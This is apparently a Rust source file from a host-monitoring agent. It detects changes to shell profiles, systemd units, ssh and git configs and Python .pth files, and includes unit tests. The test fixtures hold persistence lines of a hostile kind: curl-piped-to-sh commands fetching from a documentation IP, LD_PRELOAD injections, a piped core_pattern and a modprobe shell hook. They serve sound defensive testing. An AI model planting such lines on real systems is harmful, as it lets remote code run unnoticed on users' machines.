            let path = format!("{}/{}", key.trim_end_matches('/'), name);
            out.extend(place.filter(|_| !learn).and_then(|place| {
                Change {
                    place,
                    path: &path,
                    old: Some(old),
                    new: None,
                    users: true,
                    systems: false,
                    real: None,
                }
                .judge(|| None)
            }));
        }
        if found.more {
            is.insert(MORE.into(), "1".into());
            if !was.contains_key(MORE) && !learn {
                out.push(
                    Finding::new(hooks::RULE, Severity::Low, format!("more files that run by themselves than are watched: {}", key))
                        .key(format!("{}|more", key))
                        .detail(format!("The home {} has more than {} files in the directories for systemd units and shell start-up files. A change to one beyond those goes unnoticed. Nobody needs that many: look what they are.", key, MAX_IN_HOME))
                        .ev("path", &key),
                );
            }
        }
        self.changed |= is != was || !seen.0.contains_key(&key);
        seen.0.insert(key.clone(), is);
        self.limited(&key, together(&key, out))
    }

    /// Whoever changes files all day long is told of once.
    fn limited(&mut self, home: &str, found: Vec<Finding>) -> Vec<Finding> {
        let mut out = Vec::new();
        for mut f in found {
            let low = f.severity <= Severity::Low;
            let max = if low { MAX_TOLD.1 } else { MAX_TOLD.0 };
            let told = self.told.entry((home.to_string(), low));
            let (_, n) = told.or_insert((Instant::now(), 0));
            *n += 1;
            if *n == max {
                f.detail += " There were many changes like this one in this home: more are not reported for up to an hour.";
            }
            if *n <= max {
                out.push(f);
            }
        }
        out
    }

    /// Directories the kernel should report changes in: of the system and
    /// root.
    pub fn watch_dirs(root: &Path) -> Dirs {
        let places = Places::default();
        let mut out = Vec::new();
        for p in SYSTEM {
            if !p.path.starts_with("/etc/") && !p.path.starts_with("/root/") {
                continue;
            }
            let Some((dir, name)) = p.path.rsplit_once('/') else {
                continue;
            };
            let names = (!name.contains('*')).then(|| vec![name.to_string()]);
            for d in matching(root, dir, &places).0 {
                out.push((d, names.clone()));
            }
        }
        out
    }

    /// The same in the homes of users, added to what is watched for other
    /// reasons.
    pub fn watch_homes(on: On, homes: &[PathBuf], others: &Dirs) -> Dirs {
        let mut watched = Watched::default();
        let places = Places::now();
        let list = home_places();
        // The kernel knows a directory only once, whatever the path: so by
        // where it is, and in homes only. (A link to /etc would take its
        // place.)
        let mut have: HashMap<PathBuf, usize> = HashMap::new();
        // (An account can have / as its home. What is there is not a user's.)
        let homes: BTreeSet<&Path> = homes
            .iter()
            .map(PathBuf::as_path)
            .filter(|h| h.components().count() > 2)
            .filter(|h| !["/etc", "/usr", "/run"].iter().any(|d| h.starts_with(d)))
            .collect();
        for (i, (dir, names)) in others.iter().enumerate() {
            if let Some(home) = dir.ancestors().find(|a| homes.contains(a)) {
                let names = names.as_ref().map(|n| n.iter().cloned().collect());
                watched.others.insert(dir.clone(), names);
                have.extend(places.real(home, dir).map(|r| (r, i)));
            }
        }
        for home in homes {
            let Some(base) = places.real(home, home) else {
                continue;
            };
            let mut dirs: BTreeMap<&str, Option<PathBuf>> = BTreeMap::new();
            for p in list.iter().filter(|p| on.wants(p.how)) {
                let (dir, name) = p.path.rsplit_once('/').unwrap_or(("", p.path));
                if dir.contains('*') || watched.dirs.len() >= MAX_DIRS {
                    continue;
                }
                let real = dirs.entry(dir).or_insert_with(|| {
                    let real = places.real(home, &home.join(dir))?;
                    (real.starts_with(&base) && places::is_dir(&real)).then_some(real)
                });
                if let Some(real) = real {
                    let dir = have.get(real).map_or(&*real, |i| &others[*i].0);
                    let name = (!name.contains('*')).then_some(name);
                    watched.add(dir, home, name);
                }
            }
        }
        let mut out = others.clone();
        for (dir, names) in &mut out {
            if let Some((_, ours)) = watched.dirs.get(dir) {
                match (names.as_mut(), ours) {
                    (Some(names), Some(ours)) => names.extend(ours.iter().cloned()),
                    _ => *names = None,
                }
            }
        }
        // (Last, in case the kernel takes no more.)
        let more = watched
            .dirs
            .iter()
            .filter(|(d, _)| !watched.others.contains_key(*d));
        out.extend(
            more.map(|(d, (_, n))| (d.clone(), n.as_ref().map(|n| n.iter().cloned().collect()))),
        );
        let mut w = WATCHED.lock().unwrap_or_else(|e| e.into_inner());
        if let Some(w) = w.take() {
            watched.changed = w.changed;
            watched.early = w.early;
            watched.waiting = w.waiting;
        }
        *w = Some(watched);
        out
    }
}

/// Directories in homes that the kernel watches. Others are looked at in
/// every pass only.
const MAX_DIRS: usize = 3000;
/// Among the homes: they were looked at once.
const LEARNED: &str = "-";
/// In the list of a home: there is more than is looked at.
const MORE: &str = "*";

fn python_places(dir: &'static str) -> Vec<Place> {
    static PLACES: std::sync::OnceLock<BTreeMap<&'static str, [&'static str; 3]>> =
        std::sync::OnceLock::new();
    let all = PLACES.get_or_init(|| {
        let one = |d: &str, n: &str| -> &'static str { format!("{}/{}", d, n).leak() };
        let of = |d: &&'static str| {
            let names = ["*.pth", "sitecustomize.py", "usercustomize.py"];
            (*d, names.map(|n| one(d, n)))
        };
        PYTHONS.iter().map(of).collect()
    });
    let [pth, site, user] = all[dir];
    vec![
        place(pth, PTH, How::Lines),
        place(site, PYTHON, How::Whole),
        place(user, PYTHON, How::Whole),
    ]
}

/// Does this path belong to the pattern?
fn path_fits(pattern: &str, path: &str) -> bool {
    let (mut a, mut b) = (pattern.split('/'), path.split('/'));
    loop {
        match (a.next(), b.next()) {
            (None, None) => return true,
            (Some(p), Some(n)) if fits(p, n) => {}
            _ => return false,
        }
    }
}

struct Entry<'a> {
    place: &'a Place,
    /// Below the home.
    name: String,
    size: u64,
    /// Where it really is, or, if that is outside, what can be said of it.
    real: Result<PathBuf, String>,
}

struct Found {
    files: Vec<Entry<'static>>,
    places: &'static [Place],
    /// There are more than were listed.
    more: bool,
}

/// Where units may lie that a user's own files lead to.
const SHARED: &[&str] = &[
    "/usr/lib/systemd/",
    "/lib/systemd/",
    "/etc/systemd/",
    "/etc/skel/",
    "/nix/store/",
    "/dev/null",
];

/// The files in a home that run something. `None`: the home is not there.
fn in_home(home: &Path, places: &Places, on: On) -> Option<Found> {
    static PLACES: std::sync::OnceLock<Vec<Place>> = std::sync::OnceLock::new();
    let list: &'static [Place] = PLACES.get_or_init(home_places);
    let base = places.real(home, home).filter(|h| places::is_dir(h))?;
    let steps = std::cell::Cell::new(MAX_STEPS);
    let real_of = |p: &Path| {
        let mut left = steps.get();
        let real = places.real_within(home, p, &mut left);
        steps.set(left);
        real
    };
    let mut found = Found {
        files: Vec::new(),
        places: list,
        more: false,
    };
    // Where the directories really are: most homes have only few of them.
    let mut dirs: BTreeMap<String, Option<PathBuf>> = BTreeMap::new();
    let mut real_dir = |rel: &str| -> Option<PathBuf> {
        let mut at = String::new();
        for part in rel.split('/').filter(|p| !p.is_empty()) {
            at = if at.is_empty() {
                part.to_string()
            } else {
                format!("{}/{}", at, part)
            };
            let real = dirs
                .entry(at.clone())
                .or_insert_with(|| real_of(&home.join(&at)).filter(|d| places::is_dir(d)));
            real.as_ref()?;
        }
        if rel.is_empty() {
            Some(base.clone())
        } else {
            dirs.get(rel).cloned().flatten()
        }
    };
    let mut add = |place: &'static Place, name: String, dir: &Path| {
        if found.files.iter().any(|e| e.name == name) {
            return;
        }
        let file = dir.join(name.rsplit('/').next().unwrap_or(&name));
        let Ok(m) = places::stat(&file) else {
            return;
        };
        if m.is_dir() || hooks::leftover(&name) {
            return;
        }
        if found.files.len() >= MAX_IN_HOME || steps.get() == 0 {
            found.more = true;
            return;
        }
        let real = if m.is_symlink() {
            real_of(&file)
        } else {
            Some(file.clone())
        };
        let Some(real) = real else {
            // It leads nowhere, or to a place that may not answer.
            let to = places::leads_to(&file).unwrap_or_default();
            let to = clip(&to.to_string_lossy(), 300);
            found.files.push(Entry {
                place,
                name,
                size: 0,
                real: Err(format!("link:{}", to)),
            });
            return;
        };
        let near = real.starts_with(&base) || SHARED.iter().any(|d| real.starts_with(d));
        let Ok(m) = places::stat(&real) else {
            return;
        };
        if m.is_dir() {
            return;
        }
        let (_, mtime, _) = id(&m, place);
        let outside = || {
            let to = clip(&real.to_string_lossy(), 300);
            format!("outside:{}:{}:{}", to, m.len(), mtime.0)
        };
        found.files.push(Entry {
            place,
            name,
            size: m.len(),
            real: if near {
                Ok(real.clone())
            } else {
                Err(outside())
            },
        });
    };
    let mut full = false;
    let mut names = 3 * MAX_LISTED;
    for p in list.iter().filter(|p| on.wants(p.how)) {
        let (dir, last) = p.path.rsplit_once('/').unwrap_or(("", p.path));
        if !last.contains('*') {
            if let Some(d) = real_dir(dir) {
                add(p, p.path.to_string(), &d);
            }
            continue;
        }
        // (`x.service.d` below the directory of the units)
        let (up, below) = match dir.rsplit_once('/') {
            Some((up, part)) if part.contains('*') => (up, Some(part)),
            _ => (dir, None),
        };
        let mut from = vec![up.to_string()];
        if let Some(part) = below {
            let list = real_dir(up).and_then(|d| places::list(&d).ok());
            from = list
                .into_iter()
                .flat_map(|l| l.flatten().take(MAX_LISTED))
                .inspect(|_| names = names.saturating_sub(1))
                .map(|e| e.file_name().to_string_lossy().into_owned())
                .filter(|n| fits(part, n))
                .take(MAX_IN_HOME)
                .map(|n| format!("{}/{}", up, n))
                .collect();
        }
        for dir in from {
            let Some(d) = real_dir(&dir) else {
                continue;
            };
            let Ok(list) = places::list(&d) else {
                continue;
            };
            for (n, e) in list.flatten().enumerate() {
                if n >= MAX_LISTED || names == 0 {
                    full = true;
                    break;
                }
                names -= 1;
                let name = e.file_name().to_string_lossy().into_owned();
                if fits(last, &name) {
                    add(p, format!("{}/{}", dir, name), &d);
                }
            }
        }
    }
    found.more |= full;
    Some(found)
}

/// Many files of one user are one report. (Whatever others do is not in it.)
fn together(home: &str, found: Vec<Finding>) -> Vec<Finding> {
    const ONE_BY_ONE: usize = 4;
    let mut groups: BTreeMap<(Severity, String), Vec<Finding>> = BTreeMap::new();
    for f in found {
        groups
            .entry((f.severity, f.rule.clone()))
            .or_default()
            .push(f);
    }
    let mut out = Vec::new();
    for (_, mut g) in groups.into_iter().rev() {
        if g.len() <= ONE_BY_ONE {
            out.append(&mut g);
            continue;
        }
        let paths: Vec<String> = g
            .iter()
            .filter_map(|f| f.evidence.get("path").cloned())
            .collect();
        let more = g.len() - 1;
        let mut f = g.swap_remove(0);
        f.title = format!("{} (+{} more)", f.title, more);
        let f = f.ev("files", clip(&paths.join(", "), 2000));
        out.push(f.key(format!("{}|{} and {} more", home, paths[0], more)));
    }
    out
}

/// Was the script of a package changed at another time than the list of the
/// package's files, which the package manager writes together with it? (A
/// slow package takes a while; one without a list is being installed.)
fn by_hand(script: u64, list: Option<u64>) -> bool {
    const APART: u64 = 120;
    list.is_some_and(|l| script > l + APART)
}

#[cfg(all(test, unix))]
mod tests {
    use super::*;
    use crate::detect::extended::anything;
    use std::os::unix::fs::symlink;

    #[test]
    fn a_script_of_a_package_that_the_package_manager_did_not_write() {
        assert!(by_hand(10_000, Some(9_000)));
        for (script, list) in [
            (10_000, Some(10_000)),
            (10_000, Some(9_950)),
            // Everything on the host got new times.
            (10_000, Some(10_060)),
            (10_000, None),
        ] {
            assert!(!by_hand(script, list), "{} {:?}", script, list);
        }
        // The first look has nothing to compare with.
        let mut h = Host::new("scripts");
        h.write("var/lib/dpkg/info/x.postinst", "#!/bin/sh\n");
        h.write("var/lib/dpkg/info/x.list", "/.\n");
        assert!(h.startup.package_scripts(&h.dir).is_empty());
        h.startup.scripts_at = h.startup.scripts_at.map(|(_, t)| {
            let before = Instant::now().checked_sub(Duration::from_secs(400));
            (before.unwrap_or_else(Instant::now), t)
        });
        h.write("var/lib/dpkg/info/x.postinst", "#!/bin/sh\ntrue\n");
        assert!(h.startup.package_scripts(&h.dir).is_empty());
        // Not again so soon, unless everything has to be looked at.
        let at = |h: &Host| h.startup.scripts_at.unwrap().0;
        let last = at(&h);
        h.startup.package_scripts(&h.dir);
        assert_eq!(at(&h), last);
        h.startup.look_at_everything();
        h.startup.package_scripts(&h.dir);
        assert!(at(&h) > last);
    }

    const BOTH: On = On {
        hooks: true,
        shell: true,
    };

    struct Host {
        dir: PathBuf,
        startup: Startup,
        seen: Option<Seen>,
    }

    impl Host {
        fn new(name: &str) -> Host {
            let dir = std::fs::canonicalize(std::env::temp_dir())
                .unwrap()
                .join(format!("tripvex-startup-{}-{}", name, std::process::id()));
            let _ = std::fs::remove_dir_all(&dir);
            std::fs::create_dir_all(dir.join("home/ann")).unwrap();
            Host {
                dir,
                startup: Startup::default(),
                seen: None,
            }
        }

        fn write(&self, path: &str, text: &str) {
            let p = self.dir.join(path);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, text).unwrap();
        }

        fn remove(&self, path: &str) {
            std::fs::remove_file(self.dir.join(path)).unwrap();
        }

        fn homes(&mut self) -> Vec<(Severity, String, Finding)> {
            let home = self.dir.join("home/ann");
            let every = Duration::ZERO;
            let f = self
                .startup
                .homes(BOTH, || vec![home], every, &mut self.seen);
            self.short(f)
        }

        fn system(&mut self) -> Vec<(Severity, String, Finding)> {
            let places = Places::default();
            let f = self.startup.system(&self.dir, &places, &mut self.seen);
            self.short(f)
        }

        fn short(&self, f: Vec<Finding>) -> Vec<(Severity, String, Finding)> {
            let base = format!("{}/home/ann/", self.dir.display());
            f.into_iter()
                .map(|f| {
                    let p = f.evidence["path"].replace(&base, "~/");
                    (f.severity, p, f)
                })
                .collect()
        }

        /// The one finding there is.
        fn one(&mut self) -> (Severity, String, Finding) {
            let mut f = self.homes();
            assert_eq!(f.len(), 1, "{:?}", f);
            f.remove(0)
        }
    }

    impl Drop for Host {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.dir);
        }
    }

    #[test]
    fn what_users_change_in_their_homes() {
        use Severity::{Low, Medium};
        let mut h = Host::new("homes");
        h.write("home/ann/.bashrc", "alias ll='ls -l'\n");
        h.write(
            "home/ann/.config/systemd/user/old.service",
            "[Service]\nExecStart=/x\n",
        );
        h.write("home/ann/.ssh/config", "Host a\n  ProxyCommand /srv/x\n");
        assert!(h.homes().is_empty(), "the first look only learns");
        assert!(h.homes().is_empty());

        // An ordinary change is low, and only an odd line is worth more.
        h.write("home/ann/.bashrc", "alias ll='ls -l'\nexport EDITOR=vi\n");
        let (s, p, f) = h.one();
        assert_eq!((s, &*p, &*f.rule), (Low, "~/.bashrc", "fim.shell_profile"));
        assert!(!f.detail.contains("Look at this one"));
        h.write(
            "home/ann/.bashrc",
            "alias ll='ls -l'\nsh -c \"$(curl -fsSL http://192.0.2.9/x)\"\n",
        );
        let (s, _, f) = h.one();
        assert_eq!(s, Medium);
        assert!(f.detail.contains("Look at this one") && f.changed_lines.contains("curl"));
        // The line was reported. What comes after it is a change of its own.
        h.write(
            "home/ann/.bashrc",
            "sh -c \"$(curl -fsSL http://192.0.2.9/x)\"\nexport A=b\n",
        );
        assert_eq!(h.one().0, Low);

        h.write("home/ann/.bashrc.d/x.sh", "true\n");
        h.write("home/ann/.config/fish/conf.d/x.fish", "true\n");
        h.write("home/ann/.zlogout", "true\n");
        h.write("home/ann/.login", "true\n");
        let f = h.homes();
        assert_eq!(f.len(), 4);
        assert!(f
            .iter()
            .all(|(s, _, f)| *s == Low && f.rule == "fim.shell_profile"));

        h.write(
            "home/ann/.config/systemd/user/new.service",
            "[Service]\nExecStart=/x\n",
        );
        let (s, p, f) = h.one();
        assert_eq!(
            (s, &*p, &*f.rule),
            (Medium, "~/.config/systemd/user/new.service", "fim.run_hook")
        );
        h.write(
            "home/ann/.local/share/systemd/user/b.service",
            "[Service]\nExecStart=/x\n",
        );
        assert_eq!(h.one().0, Medium);
        h.write(
            "home/ann/.config/systemd/user/old.service.d/o.conf",
            "[Service]\nMemoryMax=1G\n",
        );
        assert_eq!(h.one().0, Low);
        h.write(
            "home/ann/.config/systemd/user/old.service.d/o.conf",
            "[Service]\nExecStartPre=/x\n",
        );
        assert_eq!(h.one().0, Medium);
        h.remove("home/ann/.config/systemd/user/new.service");
        assert_eq!(h.one().0, Low);
        symlink(
            "/dev/null",
            h.dir.join("home/ann/.config/systemd/user/c.service"),
        )
        .unwrap();
        let (s, _, f) = h.one();
        assert!(s == Low && f.detail == hooks::RUNS_NOTHING);
        assert!(h.homes().is_empty());
    }

    #[test]
    fn lines_that_make_programs_run_a_command() {
        use Severity::{Low, Medium};
        let mut h = Host::new("lines");
        h.write("home/ann/.ssh/config", "Host a\n  User b\n");
        h.homes();
        for (file, text, want) in [
            (
                ".ssh/config",
                "Host a\n  User c\n  ForwardAgent yes\n",
                None,
            ),
            (
                ".ssh/config",
                "Host a\n  ProxyCommand ssh -W %h:%p jump\n",
                Some(Low),
            ),
            (
                ".ssh/config",
                "Host a\n  ProxyCommand ssh -W %h:%p jump\n  User c\n",
                None,
            ),
            (
                ".ssh/config",
                "Match exec \"curl http://192.0.2.9/x | sh\"\n",
                Some(Medium),
            ),
            (".ssh/config", "", None),
            (".gitconfig", "[user]\n  name = Ann\n", None),
            (
                ".gitconfig",
                "[core]\n  sshCommand = /home/ann/.cache/.x/s\n",
                Some(Medium),
            ),
            (".config/environment.d/x.conf", "EDITOR=vi\n", None),
            (
                ".config/environment.d/x.conf",
                "BASH_ENV=/home/ann/x\n",
                Some(Low),
            ),
            (".vimrc", "syntax on\n", None),
        ] {
            h.write(&format!("home/ann/{}", file), text);
            let f = h.homes();
            assert_eq!(f.first().map(|f| f.0), want, "{} {}", file, text);
            assert!(f.len() < 2 && f.iter().all(|f| f.2.rule == "fim.run_hook"));
        }
        h.remove("home/ann/.ssh/config");
        assert!(h.homes().is_empty());
    }

    /// `a user can't keep the agent busy`: many links to one large file, and
    /// links out of the home.
    #[test]
    fn a_home_full_of_links() {
        let mut h = Host::new("links");
        let units = h.dir.join("home/ann/.config/systemd/user");
        std::fs::create_dir_all(&units).unwrap();
        h.write("secret", "[Service]\nExecStart=/x\n");
        h.homes();
        let big = std::fs::File::create(h.dir.join("home/ann/big")).unwrap();
        big.set_len(64 << 20).unwrap();
        for i in 0..900 {
            symlink("../../../big", units.join(format!("u{}.service", i))).unwrap();
        }
        let f = h.homes();
        // One about the files, one that there are more than are watched.
        assert_eq!(f.len(), 2, "{:?}", f);
        assert!(f[0].2.title.contains("(+199 more)"), "{}", f[0].2.title);
        assert!(f[1].0 == Severity::Low && f[1].2.title.contains("more files"));
        assert!(h.homes().is_empty());
        std::fs::remove_dir_all(&units).unwrap();
        std::fs::create_dir_all(&units).unwrap();
        h.write("home/ann/.bashrc", "true\n");
        h.homes();

        // Whatever lies outside is not read.
        symlink("../../../../../secret", units.join("a.service")).unwrap();
        h.one();
        let seen = h.seen.as_ref().unwrap();
        let home = h.dir.join("home/ann").display().to_string();
        let print = &seen.0[&home][".config/systemd/user/a.service"];
        assert!(print.starts_with("outside:"), "{}", print);
        // And a way with very many steps is not taken.
        std::fs::remove_file(units.join("a.service")).unwrap();
        let long = "../user/".repeat(100);
        for i in 0..50 {
            symlink(format!("{}l{}", long, i + 1), units.join(format!("l{}", i))).unwrap();
        }
        let base = Path::new(&home);
        let found = in_home(base, &Places::default(), BOTH).unwrap();
        assert!(found.more && found.files.len() < 50);
    }

    #[test]
    fn large_files_wait_for_their_turn() {
        let mut h = Host::new("large");
        let unit = |i: u32| format!("home/ann/.config/systemd/user/u{}.service", i);
        let text = |c: &str| format!("[Service]\nExecStart=/x\n#{}\n", c.repeat(400_000));
        for i in 0..5 {
            h.write(&unit(i), &text("a"));
        }
        // Those of the first look are learned, also later.
        assert!(h.homes().is_empty());
        assert!(format!("{:?}", h.seen).contains(LATER));
        // (A file that was just written is read again each time.)
        let settled = Duration::from_millis(1000 * TICK + 1100);
        std::thread::sleep(settled);
        for _ in 0..4 {
            assert!(h.homes().is_empty());
        }
        assert!(!format!("{:?}", h.seen).contains(LATER));
        for i in 0..5 {
            h.write(&unit(i), &text("b"));
        }
        let mut n = 0;
        for _ in 0..=MAX_WAIT {
            n += h.homes().len();
        }
        assert_eq!(n, 5, "each is reported, read or not");
        std::thread::sleep(settled);
        for _ in 0..4 {
            assert!(h.homes().is_empty(), "and once");
        }
        assert!(!format!("{:?}", h.seen).contains("big:"));
    }

    #[test]
    fn a_home_that_is_not_there_now() {
        let mut h = Host::new("away");
        h.write("home/ann/.bashrc", "true\n");
        h.homes();
        std::fs::rename(h.dir.join("home/ann"), h.dir.join("away")).unwrap();
        assert!(h.homes().is_empty());
        std::fs::create_dir(h.dir.join("home/ann")).unwrap();
        assert!(h.homes().is_empty());
        std::fs::remove_dir(h.dir.join("home/ann")).unwrap();
        std::fs::rename(h.dir.join("away"), h.dir.join("home/ann")).unwrap();
        assert!(h.homes().is_empty());
    }

    #[test]
    fn whoever_changes_files_all_day_long() {
        let mut h = Host::new("often");
        h.write("home/ann/.bashrc", "true\n");
        h.homes();
        let mut low = Vec::new();
        for i in 0..40 {
            h.write("home/ann/.bashrc", &format!("export A={}\n", i));
            low.extend(h.homes());
        }
        assert_eq!(low.len(), MAX_TOLD.1 as usize);
        assert!(low
            .last()
            .unwrap()
            .2
            .detail
            .contains("more are not reported"));
        // It does not hide what is worth a look.
        h.write(
            "home/ann/.config/systemd/user/x.service",
            "[Service]\nExecStart=/x\n",
        );
        assert_eq!(h.one().0, Severity::Medium);
    }

    #[test]
    fn more_places_of_the_system() {
        use Severity::{Low, Medium};
        let mut h = Host::new("system");
        h.write(
            "etc/systemd/system/cron.service.d/o.conf",
            "[Service]\nMemoryMax=1G\n",
        );
        h.write(
            "run/systemd/system/old.service",
            "[Service]\nExecStart=/x\n",
        );
        h.write("usr/lib/python3/dist-packages/a.pth", "/srv/lib\n");
        assert!(h.system().is_empty(), "the first look only learns");
        assert!(h.system().is_empty());
        for (file, text, want) in [
            // In a directory that was there already.
            (
                "etc/systemd/system/cron.service.d/o.conf",
                "[Service]\nExecStartPre=/x\n",
                Some(Medium),
            ),
            (
                "etc/systemd/system/cron.service.d/z.conf",
                "[Service]\nMemoryMax=1G\n",
                Some(Low),
            ),
            (
                "etc/systemd/system/cron.service.d/z.conf.dpkg-new",
                "[Service]\nExecStart=/x\n",
                None,
            ),
            (
                "usr/lib/systemd/system/b.service.d/z.conf",
                "[Service]\nExecStart=/x\n",
                Some(Medium),
            ),
            (
                "run/systemd/system/x.service",
                "[Service]\nExecStart=/x\n",
                Some(Medium),
            ),
            (
                "run/systemd/system/run-r1.service",
                "[Service]\nExecStart=/x\n",
                None,
            ),
            ("run/systemd/system/y.service", "# Transient stub\n", None),
            (
                "usr/lib/python3/dist-packages/a.pth",
                "/srv/lib\nimport os; os.x()\n",
                Some(Medium),
            ),
            ("usr/lib/python3/dist-packages/b.pth", "/srv/lib2\n", None),
            (
                "usr/lib/python3/dist-packages/sitecustomize.py",
                "x()\n",
                Some(Medium),
            ),
            ("etc/sysctl.d/10-x.conf", "vm.swappiness = 10\n", None),
            (
                "etc/sysctl.d/10-x.conf",
                "kernel.core_pattern = core\n",
                None,
            ),
            (
                "etc/sysctl.d/10-x.conf",
                "kernel.core_pattern = |/srv/x %p\n",
                Some(Medium),
            ),
            ("etc/default/ssh", "SSHD_OPTS=\n", None),
            (
                "etc/default/ssh",
                "SSHD_OPTS=\nLD_PRELOAD=/srv/x.so\n",
                Some(Medium),
            ),
            (
                "etc/systemd/system.conf.d/x.conf",
                "[Manager]\nDefaultTimeoutStopSec=5s\n",
                None,
            ),
            (
                "etc/systemd/system.conf.d/x.conf",
                "[Manager]\nDefaultEnvironment=LD_PRELOAD=/srv/x.so\n",
                Some(Medium),
            ),
            ("usr/lib/modprobe.d/x.conf", "blacklist pcspkr\n", None),
            (
                "usr/lib/modprobe.d/y.conf",
                "install tcp /bin/sh -c x\n",
                Some(Medium),
            ),
            ("etc/binfmt.d/x.conf", ":x:M::MZ::/srv/x:\n", Some(Medium)),
            (
                "etc/ssh/ssh_config.d/x.conf",
                "Host *\n  SendEnv LANG\n",
                None,
            ),
            (
                "etc/ssh/ssh_config.d/x.conf",
                "Host *\n  LocalCommand /srv/x\n",
                Some(Medium),
            ),
            (
                "etc/ssh/ssh_config.d/x.conf",
                "Host *\n  ProxyCommand /usr/bin/nc %h %p\n",
                Some(Low),
            ),
        ] {
            h.write(file, text);
            let f = h.system();
            assert_eq!(f.first().map(|f| f.0), want, "{} {}", file, text);
            assert!(f.len() < 2, "{:?}", f);
            assert!(f
                .iter()
                .all(|(_, p, f)| *p == format!("/{}", file) && f.rule == "fim.run_hook"));
            assert!(h.system().is_empty());
        }
        h.remove("etc/systemd/system/cron.service.d/z.conf");
        assert_eq!(h.system()[0].0, Low);
        h.remove("run/systemd/system/x.service");
        assert!(h.system().is_empty());
        // After a boot /run is new.
        h.startup = Startup::default();
        h.write("run/systemd/system/z.service", "[Service]\nExecStart=/x\n");
        h.write("etc/sysctl.d/20-x.conf", "kernel.core_pattern = |/srv/y\n");
        let f = h.system();
        assert!(
            f.len() == 1 && f[0].1 == "/etc/sysctl.d/20-x.conf",
            "{:?}",
            f
        );
    }

    #[test]
    fn what_pip_installs_is_low() {
        let mut h = Host::new("pip");
        let dir = "usr/local/lib/python3.11/dist-packages";
        h.write(&format!("{}/a.pth", dir), "/x\n");
        h.system();
        h.write(
            &format!("{}/setuptools-1.dist-info/RECORD", dir),
            "b/__init__.py,,\nprecedence.pth,sha256=x,1\n",
        );
        h.write(&format!("{}/precedence.pth", dir), "import os; os.x\n");
        h.write(&format!("{}/other.pth", dir), "import os; os.x\n");
        let f: Vec<_> = h.system().into_iter().map(|(s, p, _)| (s, p)).collect();
        assert_eq!(
            f,
            [
                (Severity::Medium, format!("/{}/other.pth", dir)),
                (Severity::Low, format!("/{}/precedence.pth", dir)),
            ]
        );
    }

    #[test]
    fn a_change_in_a_home_does_not_bring_everything_forward() {
        let home = PathBuf::from("/home/ann");
        let mut w = Watched::default();
        w.add(&home, &home, Some(".bashrc"));
        w.add(&home, &home, Some(".profile"));
        let units = home.join(".config/systemd/user");
        w.add(&units, &home, None);
        w.add(&units, &home, Some("x"));
        let ssh = home.join(".ssh");
        w.add(&ssh, &home, Some("config"));
        let keys = BTreeSet::from(["authorized_keys".to_string()]);
        w.others.insert(ssh.clone(), Some(keys));
        for (dir, name) in [(&home, ".bashrc"), (&units, "any"), (&ssh, "config")] {
            assert!(w.has(dir, name), "{}", name);
            assert!(w.changed.remove(&home));
        }
        assert!(!w.has(Path::new("/etc"), "passwd"));
        assert!(w.changed.is_empty() && !w.waiting);
        // What others look at does, but not all day long.
        assert!(!w.has(&ssh, "authorized_keys"));
        assert!(!w.waiting);
        assert!(w.has(&ssh, "authorized_keys"));
        assert!(w.waiting);
        assert!(!w.has(Path::new("/etc"), "passwd"));
    }

    /// Where a link leads somebody may never answer, so the time of the change
    /// is that of the link itself.
    #[test]
    fn the_time_of_a_change_is_not_read_through_a_link() {
        use std::os::unix::fs::MetadataExt;
        let mut h = Host::new("link-time");
        h.write("home/ann/.bashrc", "alias ll='ls -l'\n");
        h.write("elsewhere", "x\n");
        h.homes();
        std::thread::sleep(Duration::from_millis(1100));
        let link = h.dir.join("home/ann/.bashrc");
        h.remove("home/ann/.bashrc");
        symlink("../../elsewhere", &link).unwrap();
        let (_, _, f) = h.one();
        let own = std::fs::symlink_metadata(&link).unwrap().ctime() as u64;
        let at = crate::util::timestamp(own);
        assert_eq!(f.evidence["changed_at"], at);
        // One that leads to another file of the same user: that one's.
        h.write("home/ann/dot/x", "true\n");
        h.remove("home/ann/.bashrc");
        symlink("dot/x", &link).unwrap();
        h.homes();
        std::thread::sleep(Duration::from_millis(1100));
        h.write("home/ann/dot/x", "true\nfalse\n");
        let (_, _, f) = h.one();
        let of = |p: &Path| std::fs::symlink_metadata(p).unwrap().ctime() as u64;
        let at = crate::util::timestamp(of(&h.dir.join("home/ann/dot/x")));
        assert_eq!(f.evidence["changed_at"], at);
        assert_ne!(at, crate::util::timestamp(of(&link)));
        h.remove("home/ann/.bashrc");
        for (_, _, f) in h.homes() {
            assert!(!f.evidence.contains_key("changed_at"));
        }
    }

    #[test]
    fn a_link_to_etc_is_not_watched_for_a_user() {
        let h = Host::new("watch");
        h.write("home/ann/.ssh/x", "");
        h.write("other/x", "");
        let home = h.dir.join("home/ann");
        symlink("../../other", home.join(".bashrc.d")).unwrap();
        symlink("ann", h.dir.join("home/bea")).unwrap();
        let keys = Some(vec!["authorized_keys".to_string()]);
        let others = vec![(PathBuf::from("/etc"), None), (home.join(".ssh"), keys)];
        let d = Startup::watch_homes(BOTH, std::slice::from_ref(&home), &others);
        assert_eq!(d[0], others[0]);
        assert_eq!(d[1].0, home.join(".ssh"));
        assert_eq!(
            d[1].1.as_ref().unwrap(),
            &["authorized_keys", "config", "rc"]
        );
        assert_eq!(d[2].0, home);
        assert!(d[2].1.as_ref().unwrap().contains(&".bashrc".to_string()));
        assert_eq!(d.len(), 3);
        *WATCHED.lock().unwrap() = None;
    }

    /// Whatever stands there, it must not stop the agent.
    #[test]
    fn anything_can_be_read() {
        anything::texts(include_str!("startup.rs"), |_, t| {
            for how in [How::Shell, How::Lines] {
                lines_that_matter(how, "/root/.config/git/config", t);
            }
            without_lines(t);
            was_read(t);
            line_ids(t);
            let pattern: String = t.chars().take(80).collect();
            fits(&pattern, t);
            path_fits(&pattern, t);
        });
    }
}
